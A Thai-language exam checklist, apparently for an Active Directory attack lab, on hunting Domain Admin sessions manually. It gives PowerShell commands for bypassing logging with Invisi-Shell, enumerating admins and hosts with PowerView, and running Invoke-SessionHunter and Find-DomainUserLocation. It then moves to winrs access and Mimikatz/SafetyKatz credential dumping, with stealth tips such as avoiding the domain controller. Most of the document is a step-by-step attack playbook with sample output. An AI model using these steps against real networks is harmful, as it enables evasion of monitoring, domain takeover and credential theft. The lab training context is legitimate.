
## เช็คลิสต์ล่าหา Session แบบ Manual (ไม่ใช้ BloodHound)

## ✅ Checklist ลำดับการรัน

### ขั้นที่ 0 — เตรียมตัวก่อนรัน (ทำทุกครั้ง)

```powershell
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
. C:\AD\Tools\PowerView.ps1
```

**ทำไมต้องทำ:** Invisi-Shell = ใส่ถุงมือไม่ให้ทิ้งลายนิ้วมือ (bypass logging) ทำก่อนโหลด PowerView เสมอ

---

### ขั้นที่ 1 — หาว่า "ผู้จัดการใหญ่" คือใคร (ใครอยู่ใน Domain Admins)

```powershell
Get-DomainGroupMember -Identity "Domain Admins" -Recurse
```

```powershell
Get-DomainGroupMember -Identity "Domain Admins" -Recurse | select MemberName,MemberSID 
```

📌 **ถ้าเจอ** → จด list ชื่อ user ไว้ (เช่น `svcadmin`, `Administrator`) นี่คือ "หน้าคนร้าย" ที่เราจะตามหา

---

### ขั้นที่ 2 — หา list ห้องทั้งหมดในตึก (list เครื่องทั้งหมดในโดเมน)

```powershell
Get-DomainComputer | select -ExpandProperty dnshostname
```

📌 เก็บ list นี้ไว้เป็น `servers.txt` — **อย่ารวม DC เข้าไป** (เอกสารบอกชัด: เอา DC ออกเพื่อ OPSEC ที่ดีกว่า เพราะ DC มีการจับตาดูสูงสุด)

```powershell
notepad C:\AD\Tools\servers.txt
```

---

### ขั้นที่ 3 — เลือกวิธีล่า session (นี่คือจุดตัดสินใจสำคัญ)

| สถานการณ์                      | ใช้เครื่องมือ                            | เพราะอะไร                                             |
| ------------------------------ | ---------------------------------------- | ----------------------------------------------------- |
| ยังไม่มี local admin ที่ไหนเลย | **Invoke-SessionHunter**                 | ไม่ต้องมีสิทธิ์ admin เลย ใช้ Remote Registry อ่านแทน |
| ต้องการความเร็ว ไม่สนเสียง     | **Find-DomainUserLocation**              | ครบเครื่อง แต่ยิง SMB ตรงๆ เสียงดังกว่า               |
| อยากรู้ด้วยว่าเข้าไปต่อได้ไหม  | **Find-DomainUserLocation -CheckAccess** | เช็ค admin access ให้พร้อมในคำสั่งเดียว               |

#### ตัวเลือก A: Invoke-SessionHunter (แนะนำสุดสำหรับสอบ เพราะไม่ต้องมีอะไรเลย)

```powershell
. C:\AD\Tools\Invoke-SessionHunter.ps1
Invoke-SessionHunter -NoPortScan -RawResults -Targets C:\AD\Tools\servers.txt | select Hostname,UserSession,Access
```

#### ตัวเลือก B: Find-DomainUserLocation (ถ้าอยากได้ IP, session source ด้วย)

```powershell
Find-DomainUserLocation -Verbose
```

หรือแบบเนียนกว่า (เช็คเฉพาะ File Server):

```powershell
Find-DomainUserLocation -Stealth
```

---

### ขั้นที่ 4 — อ่านผลลัพธ์แล้วตัดสินใจ (นี่คือส่วน "เจอแล้วทำอะไรต่อ")

ผลลัพธ์จะหน้าตาแบบนี้:

```
HostName       UserSession         Access
--------       -----------         ------
dcorp-mgmt     dcorp\svcadmin      False
dcorp-adminsrv dcorp\appadmin      True
```

**อ่านตาราง 2 คอลัมน์นี้แบบนี้:**

|UserSession ตรงกับ Domain Admin?|Access = True?|ทำอะไรต่อ|
|---|---|---|
|✅ ใช่|✅ ใช่|🎯 **เจอทองคำ!** ไปขั้นที่ 5A เลย (มี local admin อยู่แล้ว)|
|✅ ใช่|❌ ไม่ (หรือ column ว่าง)|🔓 ไปขั้นที่ 5B (ต้องหาทางเข้าให้ได้ก่อน)|
|❌ ไม่ใช่ Domain Admin|-|ข้ามไปเครื่องถัดไป ไม่ต้องสนใจ|

> ในตัวอย่างจากเอกสาร: เจอ `svcadmin` (Domain Admin) session อยู่ที่ `dcorp-mgmt` แต่ `Access = False` → ต้องหาทางเข้า `dcorp-mgmt` ก่อน (ไม่ได้เข้าตรงๆ ทันที)

---

### ขั้นที่ 5A — ถ้า Access = True (มี admin สิทธิ์อยู่แล้ว)

ยืนยัน connectivity ก่อนแล้วค่อยยิง credential dump:

```powershell
winrs -r:<hostname> cmd /c "set computername && set username"
```

📌 ถ้าเข้าได้ → รัน Mimikatz/SafetyKatz เพื่อ dump credential ของ Domain Admin ที่ล็อกอินอยู่ (นี่คือ target สุดท้าย)

### ขั้นที่ 5B — ถ้า Access = False (ยังเข้าไม่ได้)

ต้องหาทางอื่นเข้าเครื่องนั้นก่อน เช่น:

- เช็ค ACL ว่ามีใครใน chain สิทธิ์ของเราที่ควบคุมเครื่องนั้นได้ไหม
- หา credential อื่นที่เป็น local admin ของเครื่องนั้น (จาก loot ที่เก็บมาก่อนหน้า)
- ลองหา privilege escalation path อื่น แล้ววนกลับมาเช็ค session อีกรอบ

---

### ขั้นที่ 6 — ถ้าไม่เจออะไรเลยในรอบแรก (ตารางว่างเปล่า หรือไม่มี Domain Admin session)

อย่าเพิ่งถอดใจ ลองสิ่งเหล่านี้:

```powershell
# เช็คด้วย RDPUsers group แทน (บางทีเป้าหมายไม่ใช่ DA แต่เป็นกลุ่มอื่น)
Find-DomainUserLocation -UserGroupIdentity "RDPUsers"

# หรือรอแล้วเช็คซ้ำ — session เปลี่ยนตามเวลา คนอาจจะยังไม่ล็อกอินตอนนี้
```

---

## 📋 สรุป Checklist แบบพกพา (ใช้ในห้องสอบ)

```
[ ] 1. RunWithRegistryNonAdmin.bat → โหลด PowerView
[ ] 2. Get-DomainGroupMember -Identity "Domain Admins" -Recurse  → จด user list
[ ] 3. Get-DomainComputer → เขียน servers.txt (ตัด DC ออก)
[ ] 4. Invoke-SessionHunter -NoPortScan -RawResults -Targets servers.txt
       | select Hostname,UserSession,Access
[ ] 5. เจอ DA session + Access=True  → dump cred ทันที (ไปขั้น privesc ต่อ)
[ ] 6. เจอ DA session + Access=False → หาทาง privesc เข้าเครื่องนั้นก่อน
[ ] 7. ไม่เจอเลย → ลอง Find-DomainUserLocation -UserGroupIdentity "RDPUsers"
       หรือรอแล้วรันซ้ำ
```

---

## 🎯 เทคนิคช่วยสอบให้ไว

- **ตั้ง alias สั้นๆ ไว้ล่วงหน้า** ก่อนเริ่มสอบ จะได้ไม่ต้องพิมพ์ path ยาวๆ ทุกครั้ง
- **เก็บ servers.txt ไว้ใช้ซ้ำได้** ทุกครั้งที่หา session ใหม่ ไม่ต้อง `Get-DomainComputer` ใหม่ทุกรอบ (ประหยัดเวลา + ลด traffic)
- **รัน Invoke-SessionHunter ซ้ำเป็นระยะ** ระหว่างที่ทำ task อื่น เพราะ session ของ Admin เปลี่ยนตลอดเวลา (เขา login/logout ไปมา) — เหมือนเช็คสมุดเซ็นชื่อทุกชั่วโมงแทนที่จะเช็คครั้งเดียวจบ